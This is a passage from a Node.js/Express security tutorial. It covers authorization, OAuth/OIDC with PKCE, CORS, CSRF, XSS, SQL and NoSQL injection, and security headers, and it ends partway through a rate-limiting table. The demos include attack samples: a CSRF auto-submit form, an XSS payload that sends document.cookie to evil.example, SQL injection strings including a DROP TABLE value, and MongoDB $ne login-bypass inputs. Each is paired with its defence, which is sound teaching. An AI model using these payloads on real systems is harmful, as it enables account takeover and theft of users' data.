- **Ownership (object-level):** may **this** user see **this** order? Only if it is theirs.

### Why it matters

The most common real-world API vulnerability is **IDOR** (insecure direct object reference), which OWASP calls BOLA (broken object
level authorization): the API checks that you are logged in, but not that the object is yours. `GET /orders/1002` returns
anyone's order if you try enough numbers.

### Code example

```js
// file: src/middleware/authorize.js
import { forbidden } from '#lib/errors';

// Authorization by role: what may this user do? Runs after authenticate.
export const requireRole = (...roles) => (req, res, next) => {
  if (!roles.includes(req.user?.role)) throw forbidden();
  next();
};
```

```js
// file: src/modules/orders/orders.routes.js
import { Router } from 'express';
import { notFound } from '#lib/errors';
import { requireRole } from '#middleware/authorize';

// Authorization by ownership. Every query is scoped to the caller, unless the caller is an admin.
export function createOrdersRouter({ orders, authenticate }) {
  const router = Router();
  router.use(authenticate);

  router.get('/', async (req, res) => {
    const list = req.user.role === 'admin' ? await orders.all() : await orders.byUser(req.user.id);
    res.json({ data: list });
  });

  router.get('/:id', async (req, res) => {
    const order = await orders.findById(Number(req.params.id));
    // 404, not 403, for someone else's order: do not confirm that it exists.
    if (!order || (order.userId !== req.user.id && req.user.role !== 'admin')) throw notFound('Order');
    res.json({ data: order });
  });

  router.post('/:id/refund', requireRole('admin', 'support'), async (req, res) => {
    const order = await orders.findById(Number(req.params.id));
    if (!order) throw notFound('Order');
    res.json({ data: { ...order, status: 'refunded' } });
  });
  return router;
}

export function createOrdersRepository(rows = []) {
  return {
    all: async () => rows.map((r) => ({ ...r })),
    byUser: async (userId) => rows.filter((r) => r.userId === userId).map((r) => ({ ...r })),
    findById: async (id) => { const r = rows.find((o) => o.id === id); return r ? { ...r } : null; },
  };
}
```

- **Role checks** are middleware: they need only `req.user`.
- **Ownership checks** need the object, so they live in the handler or, better, in the service and the **query itself**:
  `orders.byUser(req.user.id)` cannot return other users' orders, whatever the handler forgets.
- **Another user's order returns 404, exactly like a missing order.** The test compares the two bodies. A 403 would confirm that
  order 2 exists.

From the tests:

```text
┌───────────────────────────────────────────┬─────────────────────┐
│ Request                                   │ Status              │
╞═══════════════════════════════════════════╪═════════════════════╡
│ Customer reads own order                  │ 200                 │
├───────────────────────────────────────────┼─────────────────────┤
│ Customer reads another customer's order   │ 404                 │
├───────────────────────────────────────────┼─────────────────────┤
│ Admin reads any order                     │ 200                 │
├───────────────────────────────────────────┼─────────────────────┤
│ Refund without a token                    │ 401                 │
├───────────────────────────────────────────┼─────────────────────┤
│ Refund as a customer                      │ 403                 │
├───────────────────────────────────────────┼─────────────────────┤
│ Refund as admin                           │ 200                 │
├───────────────────────────────────────────┼─────────────────────┤
│ Register with "role": "admin" in the body │ 422 (strict schema) │
└───────────────────────────────────────────┴─────────────────────┘
```

### Comparison: authorization models

```text
┌─────────────────┬───────────────────────────────┬──────────────────┐
│ Model           │ Rule example                  │ Good for         │
╞═════════════════╪═══════════════════════════════╪══════════════════╡
│ RBAC            │ Admins may refund             │ Most business    │
│                 │                               │ apps             │
├─────────────────┼───────────────────────────────┼──────────────────┤
│ Ownership       │ Users read their own orders   │ Any user data    │
├─────────────────┼───────────────────────────────┼──────────────────┤
│ ABAC            │ Support may refund orders     │ Complex policies │
│ (attributes)    │ under ₹5000 in their region   │                  │
├─────────────────┼───────────────────────────────┼──────────────────┤
│ ReBAC           │ Editors of a folder may edit  │ Sharing, like    │
│ (relationships) │ its documents                 │ Google Drive     │
└─────────────────┴───────────────────────────────┴──────────────────┘
```

As rules grow, move them into one policy module (or a library such as CASL, or a service such as OpenFGA), so that they are written
once and tested directly. Roles in a JWT are a **snapshot**: a demoted admin keeps admin rights until the access token expires. For
sensitive actions, check the current role in the database.

---

## 6.8 OAuth 2.0 and OpenID Connect fundamentals

### Introduction

- **OAuth 2.0** is a protocol for **delegated authorization**: a user lets an application access an API on their behalf, without
  giving it their password. It produces **access tokens**.
- **OpenID Connect (OIDC)** is a layer on top of OAuth 2.0 for **authentication**: "log in with Google". It adds an **ID token**, a
  JWT that says who the user is.

### Why it matters

"Log in with Google/Microsoft/GitHub", company single sign-on, and identity services such as Auth0, Keycloak, Cognito and Okta all use
these protocols. Even when a library does the work, you must understand which checks are required.

### Roles

```text
┌────────────────────────────┬───────────────────────────────────────┐
│ Role                       │ In "log in with Google" for your shop │
╞════════════════════════════╪═══════════════════════════════════════╡
│ Resource owner             │ The user                              │
├────────────────────────────┼───────────────────────────────────────┤
│ Client                     │ Your application                      │
├────────────────────────────┼───────────────────────────────────────┤
│ Authorization server       │ Google's login service                │
│ (identity provider)        │                                       │
├────────────────────────────┼───────────────────────────────────────┤
│ Resource server            │ An API that accepts the access token  │
└────────────────────────────┴───────────────────────────────────────┘
```

### How it works: authorization code flow with PKCE

```mermaid
sequenceDiagram
    participant U as User's browser
    participant App as Your server
    participant IdP as Identity provider
    U->>App: click "Log in with Google"
    App->>App: create state, nonce, PKCE verifier, keep them in the session
    App-->>U: redirect to IdP /authorize (client_id, redirect_uri, state, nonce, code_challenge)
    U->>IdP: log in, consent
    IdP-->>U: redirect to /callback?code=...&state=...
    U->>App: GET /callback?code&state
    App->>App: state matches the session?
    App->>IdP: POST /token (code, code_verifier) - server to server
    IdP-->>App: id_token (JWT), access_token
    App->>App: verify id_token: signature (JWKS), iss, aud, exp, nonce
    App-->>U: your own session or tokens
```

The demo runs the whole flow against a small fake identity provider:

```js
// file: demos/oidc.mjs
// The parts of an OpenID Connect login that your server does: PKCE, state, and verifying the ID token.
// A tiny fake identity provider (IdP) plays the role of Google, Auth0 or Keycloak.
import { createHash, randomBytes } from 'node:crypto';
import http from 'node:http';
import { SignJWT, createRemoteJWKSet, exportJWK, generateKeyPair, jwtVerify } from 'jose';

// ---- Fake IdP: signs ID tokens with its private key, publishes its public keys (JWKS).
const { privateKey, publicKey } = await generateKeyPair('ES256');
const jwk = { ...(await exportJWK(publicKey)), kid: 'key-1', alg: 'ES256', use: 'sig' };
const issued = new Map();                                   // authorization code -> { challenge, nonce }
const idp = http.createServer(async (req, res) => {
  const url = new URL(req.url, 'http://idp');
  if (url.pathname === '/jwks') return res.end(JSON.stringify({ keys: [jwk] }));
  if (url.pathname === '/authorize') {                       // the user logged in at the IdP; redirect back with a code
    const code = randomBytes(16).toString('base64url');
    issued.set(code, { challenge: url.searchParams.get('code_challenge'), nonce: url.searchParams.get('nonce') });
    return res.writeHead(302, { location: `http://app/callback?code=${code}&state=${url.searchParams.get('state')}` }).end();
  }
  if (url.pathname === '/token') {                           // back channel: exchange code + verifier for tokens
    let body = ''; for await (const c of req) body += c;
    const p = new URLSearchParams(body);
    const grant = issued.get(p.get('code'));
    issued.delete(p.get('code'));                            // codes work once
    const challenge = createHash('sha256').update(p.get('code_verifier') ?? '').digest('base64url');
    if (!grant || grant.challenge !== challenge) return res.writeHead(400).end('{"error":"invalid_grant"}');
    const idToken = await new SignJWT({ email: 'asha@example.com', email_verified: true, nonce: grant.nonce })
      .setProtectedHeader({ alg: 'ES256', kid: 'key-1' }).setIssuer(issuer).setAudience('shop-client-id')
      .setSubject('idp-user-123').setIssuedAt().setExpirationTime('5m').sign(privateKey);
    return res.end(JSON.stringify({ id_token: idToken, access_token: 'opaque-idp-token', token_type: 'Bearer' }));
  }
  res.writeHead(404).end();
});
await new Promise((r) => idp.listen(0, r));
const issuer = `http://localhost:${idp.address().port}`;

// ---- Your server.
const jwks = createRemoteJWKSet(new URL(`${issuer}/jwks`));   // fetched once, cached, refreshed on unknown kid

// 1. Start login: create secrets, keep them in the user's session, redirect to the IdP.
const verifier = randomBytes(32).toString('base64url');
const state = randomBytes(16).toString('base64url');
const nonce = randomBytes(16).toString('base64url');
const challenge = createHash('sha256').update(verifier).digest('base64url');
const authorize = new URL(`${issuer}/authorize`);
authorize.search = new URLSearchParams({ response_type: 'code', client_id: 'shop-client-id', redirect_uri: 'http://app/callback',
  scope: 'openid email', state, nonce, code_challenge: challenge, code_challenge_method: 'S256' });
console.log('1. redirect the browser to:', authorize.href.replace(/=[\w-]{20,}/g, '=...'));

// 2. The browser comes back to /callback?code=...&state=...
const back = new URL((await fetch(authorize, { redirect: 'manual' })).headers.get('location'));
console.log('2. callback state matches the session:', back.searchParams.get('state') === state);

// 3. Exchange the code. An attacker who intercepted only the code cannot, without the verifier.
const exchange = (code, codeVerifier) => fetch(`${issuer}/token`, { method: 'POST',
  body: new URLSearchParams({ grant_type: 'authorization_code', code, code_verifier: codeVerifier, redirect_uri: 'http://app/callback' }) });
const tokens = await (await exchange(back.searchParams.get('code'), verifier)).json();
console.log('3. code exchanged for tokens:', Object.keys(tokens).join(', '));
console.log('   same code again:', (await exchange(back.searchParams.get('code'), verifier)).status);

// 4. Verify the ID token: signature (JWKS), issuer, audience, expiry, and the nonce.
const { payload } = await jwtVerify(tokens.id_token, jwks, { issuer, audience: 'shop-client-id', algorithms: ['ES256'] });
console.log('4. verified ID token: sub', payload.sub, '| email', payload.email, '| nonce ok', payload.nonce === nonce);
await jwtVerify(tokens.id_token, jwks, { issuer, audience: 'another-app' }).catch((e) => console.log('   for another client:', e.code));

// 5. Find or create the local user by (issuer, sub), never by email alone; then start your own session.
console.log('5. local account key:', JSON.stringify({ iss: payload.iss.replace(/\d+$/, 'PORT'), sub: payload.sub }));
idp.close();
```

```text
$ node demos/oidc.mjs
1. redirect the browser to: http://localhost:32929/authorize?response_type=code&client_id=shop-client-id&redirect_uri=http%3A%2F%2Fapp%2Fcallback&scope=openid+email&state=...&nonce=...&code_challenge=...&code_challenge_method=S256
2. callback state matches the session: true
3. code exchanged for tokens: id_token, access_token, token_type
   same code again: 400
4. verified ID token: sub idp-user-123 | email asha@example.com | nonce ok true
   for another client: ERR_JWT_CLAIM_VALIDATION_FAILED
5. local account key: {"iss":"http://localhost:PORT","sub":"idp-user-123"}
```

What each value protects against:

```text
┌───────────────┬────────────────────────────────────────────────────┐
│ Value         │ Protects against                                   │
╞═══════════════╪════════════════════════════════════════════════════╡
│ state         │ CSRF on the callback: an attacker logging you in   │
│               │ to their account                                   │
├───────────────┼────────────────────────────────────────────────────┤
│ PKCE verifier │ A stolen authorization code being exchanged by     │
│ and challenge │ someone else                                       │
├───────────────┼────────────────────────────────────────────────────┤
│ nonce         │ A stolen ID token being replayed in another login  │
├───────────────┼────────────────────────────────────────────────────┤
│ Code works    │ Replay of the code                                 │
│ once          │                                                    │
├───────────────┼────────────────────────────────────────────────────┤
│ aud check     │ An ID token issued for another app being accepted  │
│               │ by yours                                           │
├───────────────┼────────────────────────────────────────────────────┤
│ JWKS by kid   │ Key rotation at the provider without your code     │
│               │ changing                                           │
└───────────────┴────────────────────────────────────────────────────┘
```

- **PKCE** (Proof Key for Code Exchange): the app sends a hash of a random verifier at the start, and the verifier itself when
  exchanging the code. An intercepted code is useless without the verifier. RFC 9700 (OAuth security best practice) recommends
  PKCE for all clients, and the OAuth 2.1 draft requires it.
- **`createRemoteJWKSet`** downloads the provider's public keys, caches them, and fetches again when a token has an unknown key id.
- **Identify users by `(iss, sub)`**, never by email alone. Emails change, and some providers let users set unverified emails; linking
  accounts by email has caused account takeovers.
- **Do not build this by hand in production.** Use a certified library (`openid-client`, or Passport strategies) or your identity
  provider's SDK. The demo shows what those libraries check, so that you can configure and debug them.

### Which flow for which client

```text
┌──────────────────────┬─────────────────────────────────────────────┐
│ Client               │ Flow                                        │
╞══════════════════════╪═════════════════════════════════════════════╡
│ Web app with a       │ Authorization code + PKCE (the backend      │
│ backend              │ keeps the tokens)                           │
├──────────────────────┼─────────────────────────────────────────────┤
│ SPA without a        │ Authorization code + PKCE; better: a small  │
│ backend              │ backend-for-frontend                        │
├──────────────────────┼─────────────────────────────────────────────┤
│ Mobile app           │ Authorization code + PKCE with the system   │
│                      │ browser                                     │
├──────────────────────┼─────────────────────────────────────────────┤
│ Service to service   │ Client credentials (no user)                │
├──────────────────────┼─────────────────────────────────────────────┤
│ TV or CLI            │ Device authorization flow                   │
├──────────────────────┼─────────────────────────────────────────────┤
│ Implicit flow,       │ Deprecated: do not use                      │
│ password grant       │                                             │
└──────────────────────┴─────────────────────────────────────────────┘
```

---

## 6.9 CORS

### Introduction

Browsers block a page from **reading** responses from another **origin** (scheme + host + port) unless that server allows it. This
is the **same-origin policy**. **CORS** (Cross-Origin Resource Sharing) is how a server allows specific origins.

### Why it matters

Your React app on `https://shop.example` calling `https://api.shop.example` is cross-origin, so the API must allow it. Misconfigured
CORS is either broken (the app cannot call the API) or dangerous (any site can read users' data with their cookies).

### How it works

```mermaid
sequenceDiagram
    participant P as Page on shop.example
    participant B as Browser
    participant A as API
    P->>B: fetch(DELETE /orders/1, credentials)
    B->>A: OPTIONS /orders/1 (preflight)<br/>Origin, Access-Control-Request-Method
    A-->>B: 204 Access-Control-Allow-Origin: https://shop.example<br/>Allow-Credentials: true
    B->>A: DELETE /orders/1 (with cookies)
    A-->>B: 204 + Allow-Origin
    B-->>P: response readable
```

A **preflight** OPTIONS request is sent first for "non-simple" requests: methods other than GET, HEAD and POST, JSON bodies, or
custom headers such as `Authorization`.

```js
// file: demos/cors.mjs
// CORS is enforced by browsers. A server sees every request; CORS only decides whether a page may read the answer.
import express from 'express';
import { corsPolicy } from '../src/middleware/security.js';

const app = express();
app.use(corsPolicy(['https://shop.example']));
app.delete('/orders/1', (req, res) => { console.log('   server handled DELETE from', req.get('origin')); res.status(204).end(); });

const server = app.listen(0, async () => {
  const url = `http://localhost:${server.address().port}/orders/1`;
  for (const origin of ['https://shop.example', 'https://evil.example']) {
    const pre = await fetch(url, { method: 'OPTIONS', headers: { origin, 'access-control-request-method': 'DELETE' } });
    console.log(`preflight from ${origin}: ${pre.status}, allow-origin = ${pre.headers.get('access-control-allow-origin')}`);
  }
  console.log('a non-browser client ignores CORS completely:');
  await fetch(url, { method: 'DELETE', headers: { origin: 'https://evil.example' } });
  server.close();
});
```

```text
$ node demos/cors.mjs
preflight from https://shop.example: 204, allow-origin = https://shop.example
preflight from https://evil.example: 200, allow-origin = null
a non-browser client ignores CORS completely:
   server handled DELETE from https://evil.example
```

- The disallowed origin got no `Access-Control-Allow-Origin`, so a browser would refuse to send the real request. (The 200 is
  Express's automatic answer to OPTIONS; the missing header is what matters.)
- **CORS protects users' browsers, not your server.** The last line shows a script sending the DELETE anyway. Authentication and
  authorization protect the server.

The policy used by the API:

```js
// file: src/middleware/security.js
import cors from 'cors';
import helmet from 'helmet';

// Security headers. This is a JSON API: the strictest Content-Security-Policy is possible.
export const securityHeaders = () => helmet({
  // useDefaults: false, or Helmet merges its default directives (script-src 'self', style-src ... 'unsafe-inline')
  // into this list, and the policy is weaker than it looks.
  contentSecurityPolicy: { useDefaults: false, directives: { defaultSrc: ["'none'"], frameAncestors: ["'none'"] } },
  crossOriginResourcePolicy: { policy: 'same-site' },
});

// CORS: which browser origins may read responses. It does not protect the server from non-browser clients.
export const corsPolicy = (allowedOrigins) => cors({
  origin: (origin, cb) => cb(null, allowedOrigins.includes(origin)),   // true = echo this origin back
  credentials: true,                                  // allow the refresh-token cookie
  methods: ['GET', 'POST', 'PATCH', 'DELETE'],
  allowedHeaders: ['Content-Type', 'Authorization', 'X-Request-Id'],
  exposedHeaders: ['X-Request-Id', 'RateLimit', 'RateLimit-Policy'],
  maxAge: 600,                                        // browsers may cache the preflight for 10 minutes
});
```

```text
┌────────────────┬─────────────────────┬─────────────────────────────┐
│ Option         │ Here                │ Why                         │
╞════════════════╪═════════════════════╪═════════════════════════════╡
│ origin         │ Allow-list from     │ Never reflect any origin    │
│                │ configuration       │ with credentials            │
├────────────────┼─────────────────────┼─────────────────────────────┤
│ credentials    │ true                │ The refresh-token cookie    │
│                │                     │ must be sent                │
├────────────────┼─────────────────────┼─────────────────────────────┤
│ allowedHeaders │ Content-Type,       │ Only what the app sends     │
│                │ Authorization,      │                             │
│                │ X-Request-Id        │                             │
├────────────────┼─────────────────────┼─────────────────────────────┤
│ exposedHeaders │ X-Request-Id,       │ Otherwise JavaScript cannot │
│                │ RateLimit headers   │ read them                   │
├────────────────┼─────────────────────┼─────────────────────────────┤
│ maxAge         │ 600                 │ Fewer preflight requests    │
└────────────────┴─────────────────────┴─────────────────────────────┘
```

`Access-Control-Allow-Origin: *` is fine for public, read-only data without credentials. Browsers refuse `*` together with
credentials; reflecting the request's `Origin` header back for every origin "works around" that, and gives every site on the
internet access with your users' cookies.

---

## 6.10 CSRF

### Introduction

**Cross-Site Request Forgery**: a page on another site makes the user's browser send a request to your site. If your site
authenticates with **cookies**, the browser attaches them automatically, and the request runs as the user.

### Why it matters

Any cookie-authenticated route that changes state is a target: transfer money, change email, refresh a token, log out.

### How it works

```html
<!-- on evil.example -->
<form action="https://api.shop.example/auth/logout" method="POST"></form>
<script>document.forms[0].submit()</script>
```

The attacker cannot read the response (CORS), but does not need to: the action already happened.

### Defences

```text
┌─────────────┬───────────────────────────┬──────────────────────────┐
│ Defence     │ How                       │ Notes                    │
╞═════════════╪═══════════════════════════╪══════════════════════════╡
│ SameSite    │ Lax or Strict: not sent   │ Strong default; not      │
│ cookies     │ on cross-site POSTs       │ alone for old browsers   │
│             │                           │ or same-site attacks     │
├─────────────┼───────────────────────────┼──────────────────────────┤
│ Origin      │ Reject unknown Origin on  │ Simple; used here        │
│ check       │ state-changing requests   │                          │
├─────────────┼───────────────────────────┼──────────────────────────┤
│ Fetch       │ Reject Sec-Fetch-Site:    │ All current browsers     │
│ Metadata    │ cross-site                │ send it                  │
├─────────────┼───────────────────────────┼──────────────────────────┤
│ CSRF token  │ Secret per session in a   │ Classic; needed for      │
│             │ form field or header      │ server-rendered forms in │
│             │                           │ older setups             │
├─────────────┼───────────────────────────┼──────────────────────────┤
│ Header-only │ Authorization: Bearer     │ Not sent automatically,  │
│ auth        │ from JavaScript           │ so no CSRF               │
└─────────────┴───────────────────────────┴──────────────────────────┘
```

```js
// file: src/middleware/same-origin.js
import { forbidden } from '#lib/errors';

// CSRF defence for routes authenticated by a cookie. Browsers set these headers themselves,
// and a page on another site cannot change them.
export function requireTrustedOrigin(allowedOrigins) {
  return (req, res, next) => {
    const origin = req.get('origin');
    if (origin !== undefined) {
      if (!allowedOrigins.includes(origin)) throw forbidden('Cross-site request blocked');
      return next();
    }
    // No Origin header: fall back to Fetch Metadata, sent by all current browsers.
    const site = req.get('sec-fetch-site');
    if (site === 'cross-site') throw forbidden('Cross-site request blocked');
    next();                          // not a browser (curl, a mobile app): no ambient cookies, no CSRF
  };
}
```

From the tests: a refresh with `Origin: https://evil.example` gets 403; one with `Sec-Fetch-Site: cross-site` and no Origin gets
403; one from the allowed origin gets 200.

This API uses three layers on the refresh cookie: `SameSite=Strict`, `Path=/auth`, and the origin check. Routes using **Bearer
tokens** need none of this, which is one reason they are attractive for APIs.

---

## 6.11 XSS

### Introduction

**Cross-Site Scripting**: an attacker's input is placed in a page as **code**, so it runs in other users' browsers with your site's
permissions: reading their data, acting as them, stealing tokens from `localStorage`.

### Why it matters

It is a frontend vulnerability that backend engineers cause and prevent: by how they store, return and serve user content.

```js
// file: demos/xss.mjs
import express from 'express';
import { securityHeaders } from '../src/middleware/security.js';

const escapeHtml = (s) => String(s).replace(/[&<>"']/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' })[c]);
const review = { author: 'Ravi', text: '<img src=x onerror="fetch(`https://evil.example/?c=`+document.cookie)">' };

const app = express();
app.get('/unsafe', (req, res) => res.send(`<p>${review.author}: ${review.text}</p>`));
app.get('/escaped', (req, res) => res.send(`<p>${escapeHtml(review.author)}: ${escapeHtml(review.text)}</p>`));
app.get('/api/review', securityHeaders(), (req, res) => res.json(review));   // JSON API with strict headers

const server = app.listen(0, async () => {
  const b = `http://localhost:${server.address().port}`;
  console.log('unsafe :', await (await fetch(`${b}/unsafe`)).text());
  console.log('escaped:', await (await fetch(`${b}/escaped`)).text());
  const api = await fetch(`${b}/api/review`);
  console.log('JSON API content-type:', api.headers.get('content-type'));
  console.log('CSP:', api.headers.get('content-security-policy'));
  console.log('nosniff:', api.headers.get('x-content-type-options'));
  server.close();
});
```

```text
$ node demos/xss.mjs
unsafe : <p>Ravi: <img src=x onerror="fetch(`https://evil.example/?c=`+document.cookie)"></p>
escaped: <p>Ravi: &lt;img src=x onerror=&quot;fetch(`https://evil.example/?c=`+document.cookie)&quot;&gt;</p>
JSON API content-type: application/json; charset=utf-8
CSP: default-src 'none';frame-ancestors 'none'
nosniff: nosniff
```

The unsafe page would send every visitor's cookies to the attacker. Escaping turns the markup into visible text.

### Defences, from the backend side

```text
┌───────────────────────────┬────────────────────────────────────────┐
│ Defence                   │ Where                                  │
╞═══════════════════════════╪════════════════════════════════════════╡
│ Escape output for its     │ Template engines do this by default;   │
│ context (HTML, attribute, │ React does too                         │
│ URL, JS)                  │                                        │
├───────────────────────────┼────────────────────────────────────────┤
│ Never insert raw HTML     │ dangerouslySetInnerHTML, innerHTML,    │
│                           │ unescaped template syntax              │
├───────────────────────────┼────────────────────────────────────────┤
│ Sanitize when HTML is     │ DOMPurify, sanitize-html, with an      │
│ required                  │ allow-list of tags                     │
├───────────────────────────┼────────────────────────────────────────┤
│ Content-Security-Policy   │ Blocks inline scripts and unknown      │
│                           │ sources even if escaping fails         │
├───────────────────────────┼────────────────────────────────────────┤
│ Serve JSON as             │ Browsers will not run it as HTML or    │
│ application/json, with    │ script                                 │
│ nosniff                   │                                        │
├───────────────────────────┼────────────────────────────────────────┤
│ HttpOnly cookies          │ Scripts cannot read session or refresh │
│                           │ tokens                                 │
├───────────────────────────┼────────────────────────────────────────┤
│ Serve user uploads from   │ An uploaded HTML or SVG cannot run on  │
│ another domain            │ your site                              │
└───────────────────────────┴────────────────────────────────────────┘
```

Store user input **as entered**, and escape it **when output**: the right escaping depends on where it goes (HTML, a URL, a CSV file
opened in Excel), which is not known when it is saved.

---

## 6.12 SQL and NoSQL injection

### Introduction

**Injection** happens when user input becomes part of a **command**: SQL, a MongoDB query, a shell command
([section 3.6](03-NodeJS-Internals.md#36-process-and-child_process)), a file path ([section 4.3](04-Core-Modules.md#43-path)).

### SQL injection

```js
// file: demos/sql-injection.mjs
import { DatabaseSync } from 'node:sqlite';
const db = new DatabaseSync(':memory:');
db.exec(`CREATE TABLE users (id INTEGER PRIMARY KEY, email TEXT, role TEXT);
         INSERT INTO users (email, role) VALUES ('asha@example.com', 'customer'), ('admin@example.com', 'admin');`);

const input = "nobody@example.com' OR '1'='1";                  // typed into a login or search form

const concatenated = db.prepare(`SELECT email, role FROM users WHERE email = '${input}'`).all();
console.log('string concatenation returns:', concatenated);

const parameterized = db.prepare('SELECT email, role FROM users WHERE email = ?').all(input);
console.log('parameter returns          :', parameterized);

// Identifiers (column names) cannot be parameters: use an allow-list.
const SORTABLE = { email: 'email', role: 'role' };
const sort = 'email; DROP TABLE users';
console.log('allow-listed sort column   :', SORTABLE[sort] ?? 'rejected');
```

```text
$ node demos/sql-injection.mjs
string concatenation returns: [
  [Object: null prototype] {
    email: 'asha@example.com',
    role: 'customer'
  },
  [Object: null prototype] {
    email: 'admin@example.com',
    role: 'admin'
  }
]
parameter returns          : []
allow-listed sort column   : rejected
```

(The demo uses `node:sqlite`, built into Node; the same applies to PostgreSQL and MySQL.)

The input `nobody@example.com' OR '1'='1` closed the string and added a condition that is always true. With a **parameter** (`?`
here, `$1` in PostgreSQL), the database receives the value separately from the SQL, and it can only ever be a value.

- **Always use parameters** for values. ORMs and query builders do, except in their "raw" functions.
- **Identifiers cannot be parameters**: table names, column names, `ORDER BY` fields, `ASC`/`DESC`. Use an **allow-list** that maps
  user choices to fixed strings, as the sort map in [section 5.9](05-Express-and-API-Development.md#59-request-validation) does.
- Watch template literals: `` sql`...${x}` `` is safe in libraries that use tagged templates for parameters, but `` `...${x}` ``
  passed to `query()` is concatenation.
- Connect with a database user that has **only the permissions the app needs** (see
  [PostgreSQL roles](../postgreSQL/15-Production-Database-Engineering.md)).

### NoSQL injection

MongoDB queries are objects. If an object arrives where your code expected a string, it can contain **operators**.

```js
// file: demos/nosql-injection.mjs
// MongoDB-style queries: an object where a string was expected changes the meaning of the query.
import express from 'express';
import { Query } from 'mingo';                                 // evaluates MongoDB queries in memory
import { z } from 'zod';

const users = [{ email: 'asha@example.com', password: 'hash-a' }, { email: 'admin@example.com', password: 'hash-b' }];
const find = (filter) => new Query(filter).find(users).all().map((u) => u.email);

const app = express();
app.set('query parser', 'extended');                         // Express 4's default: parses a[b]=c into objects
app.use(express.json());
app.get('/users', (req, res) => res.json({ query: req.query, found: find({ email: req.query.email }) }));
app.post('/login', (req, res) => res.json({ found: find({ email: req.body.email, password: req.body.password }) }));
const safe = z.strictObject({ email: z.email(), password: z.string() });
app.post('/login-safe', (req, res) => {
  const r = safe.safeParse(req.body);
  res.status(r.success ? 200 : 422).json(r.success ? { found: find(r.data) } : { error: 'invalid input' });
});

const server = app.listen(0, async () => {
  const b = `http://localhost:${server.address().port}`;
  const post = (path, body) => fetch(b + path, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(body) }).then((r) => r.json());
  console.log('?email[$ne]=x    ->', JSON.stringify(await (await fetch(`${b}/users?email[$ne]=x`)).json()));
  console.log('login with $ne   ->', JSON.stringify(await post('/login', { email: 'admin@example.com', password: { $ne: null } })));
  console.log('validated login  ->', JSON.stringify(await post('/login-safe', { email: 'admin@example.com', password: { $ne: null } })));
  server.close();
});
```

```text
$ node demos/nosql-injection.mjs
?email[$ne]=x    -> {"query":{"email":{"$ne":"x"}},"found":["asha@example.com","admin@example.com"]}
login with $ne   -> {"found":["admin@example.com"]}
validated login  -> {"error":"invalid input"}
```

(The demo uses `mingo`, which evaluates MongoDB queries in memory, so no database is needed.)

- `{ password: { $ne: null } }` matches any password: login as admin without knowing it.
- The query string version only works with the **extended** query parser, Express 4's default. Express 5's simple parser does not
  build objects from `a[b]=c`, but **JSON bodies** can still contain objects.
- **The fix is validation**: a schema that requires a string rejects the object. Never pass `req.body` or `req.query` directly as a
  filter. Mongoose's `sanitizeFilter` option and `express-mongo-sanitize` are extra layers, not replacements.
- Never use `$where` or `$function` with user input: they run JavaScript on the database server.

---

## 6.13 Helmet and security headers

### Introduction

**Security headers** tell browsers to enable protections: refuse to be framed, use HTTPS only, do not guess content types, block
unexpected scripts. **Helmet** sets a good set of them in one line.

### The headers, as this API sends them

```js
// file: demos/headers.mjs
import express from 'express';
import { securityHeaders } from '../src/middleware/security.js';
const app = express();
app.use(securityHeaders());
app.get('/', (req, res) => res.json({ ok: true }));
const server = app.listen(0, async () => {
  const res = await fetch(`http://localhost:${server.address().port}/`);
  for (const [k, v] of res.headers) if (!['date', 'connection', 'keep-alive', 'content-length', 'etag'].includes(k)) console.log(`${k}: ${v}`);
  server.close();
});
```

```text
$ node demos/headers.mjs
content-security-policy: default-src 'none';frame-ancestors 'none'
content-type: application/json; charset=utf-8
cross-origin-opener-policy: same-origin
cross-origin-resource-policy: same-site
origin-agent-cluster: ?1
referrer-policy: no-referrer
strict-transport-security: max-age=31536000; includeSubDomains
x-content-type-options: nosniff
x-dns-prefetch-control: off
x-download-options: noopen
x-frame-options: SAMEORIGIN
x-permitted-cross-domain-policies: none
x-xss-protection: 0
```

```text
┌──────────────────────────────┬─────────────────────────────────────┐
│ Header                       │ Protects against                    │
╞══════════════════════════════╪═════════════════════════════════════╡
│ Content-Security-Policy      │ XSS, data theft by injected         │
│                              │ scripts, framing (frame-ancestors)  │
├──────────────────────────────┼─────────────────────────────────────┤
│ Strict-Transport-Security    │ Downgrade to HTTP; remembered by    │
│                              │ the browser for max-age             │
├──────────────────────────────┼─────────────────────────────────────┤
│ X-Content-Type-Options:      │ Browsers running a file as a        │
│ nosniff                      │ different type                      │
├──────────────────────────────┼─────────────────────────────────────┤
│ X-Frame-Options              │ Clickjacking in older browsers (CSP │
│                              │ frame-ancestors is newer)           │
├──────────────────────────────┼─────────────────────────────────────┤
│ Referrer-Policy              │ Leaking URLs with tokens to other   │
│                              │ sites                               │
├──────────────────────────────┼─────────────────────────────────────┤
│ Cross-Origin-Resource-Policy │ Other sites embedding your          │
│                              │ responses                           │
├──────────────────────────────┼─────────────────────────────────────┤
│ X-XSS-Protection: 0          │ Disables an old, buggy browser      │
│                              │ filter on purpose                   │
└──────────────────────────────┴─────────────────────────────────────┘
```

### A trap found while writing this chapter

The first version passed `directives: { defaultSrc: ["'none'"], ... }` and expected exactly that policy. The test showed what was
actually sent (one line, wrapped here):

```text
default-src 'none';base-uri 'self';font-src 'self' https: data:;form-action 'self';frame-ancestors 'none';img-src 'self' data:;
object-src 'none';script-src 'self';script-src-attr 'none';style-src 'self' https: 'unsafe-inline';upgrade-insecure-requests
```

Helmet **merges its defaults** with your directives, including `'unsafe-inline'` styles. For an API that never serves HTML, the strict
policy is right, and requires `useDefaults: false`. Always check the headers your server really sends, with a test or
`curl -I`.

For a server that renders HTML, the CSP needs real work: list script sources, use nonces for inline scripts, and start with
`Content-Security-Policy-Report-Only` to collect violations before enforcing. HSTS should be sent only over HTTPS, and
`includeSubDomains` only if every subdomain supports HTTPS. These headers are often set by the reverse proxy or CDN instead; set them
in one place, and check that they arrive.

---

## 6.14 Rate limiting and brute-force protection

### Introduction

[Section 5.13](05-Express-and-API-Development.md#513-rate-limiting) introduced rate limiting per IP. Login needs more, because
attackers adapt.

### Attacks on login

```text
┌─────────────┬──────────────────────────┬───────────────────────────┐
│ Attack      │ Pattern                  │ Defence                   │
╞═════════════╪══════════════════════════╪═══════════════════════════╡
│ Brute force │ Many passwords against   │ Per-account limit with    │
│             │ one account              │ increasing lockout        │
├─────────────┼──────────────────────────┼───────────────────────────┤
│ Password    │ One common password      │ Per-IP limit;             │
│ spraying    │ against many accounts    │ breached-password checks  │
├─────────────┼──────────────────────────┼───────────────────────────┤
